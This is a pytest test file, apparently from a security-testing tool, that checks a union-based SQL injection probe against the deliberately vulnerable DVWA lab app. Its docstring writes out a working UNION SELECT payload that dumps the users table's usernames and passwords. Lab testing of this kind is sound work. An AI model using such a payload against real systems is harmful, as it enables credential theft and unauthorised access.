"""`sqli_union_based` live, against DVWA's own SQL Injection page. Confirmed by hand before
writing this test (logged in, security=low):

    ?id=1' UNION SELECT user,password FROM users-- -
    -> six result blocks, every real row of the users table, vs one for plain id=1.

See test_sqli_error_based_lab.py for how to run this from a container (DVWA has no published
host port)."""

import os

import pytest
from red.adapters.http import HttpTool
from red.domains.web import dvwa_auth, sqli_union_based

DVWA = sqli_union_based.DVWA_INTERNAL

pytestmark = [
    pytest.mark.lab,
    pytest.mark.slow,
    pytest.mark.skipif(os.environ.get("TRIAD_LAB") != "1", reason="needs the lab: set TRIAD_LAB=1"),
]


def test_union_based_probe_finds_the_real_sqli_on_dvwa():
    with HttpTool("EXR-20261226-LAB") as http:
        assert dvwa_auth.login_and_set_security_low(http, DVWA), "DVWA login/security setup failed"
        finding = sqli_union_based.run(http, base_url=DVWA)
    assert finding is not None, "the union-based probe did not verify the known DVWA sqli"
    assert finding.candidate.cwe_id == "CWE-89"
    print(f"\nsqli_union_based verdict={finding.verdict.value} title={finding.candidate.title!r}")
    print(f"observed: {finding.proof.observed}")
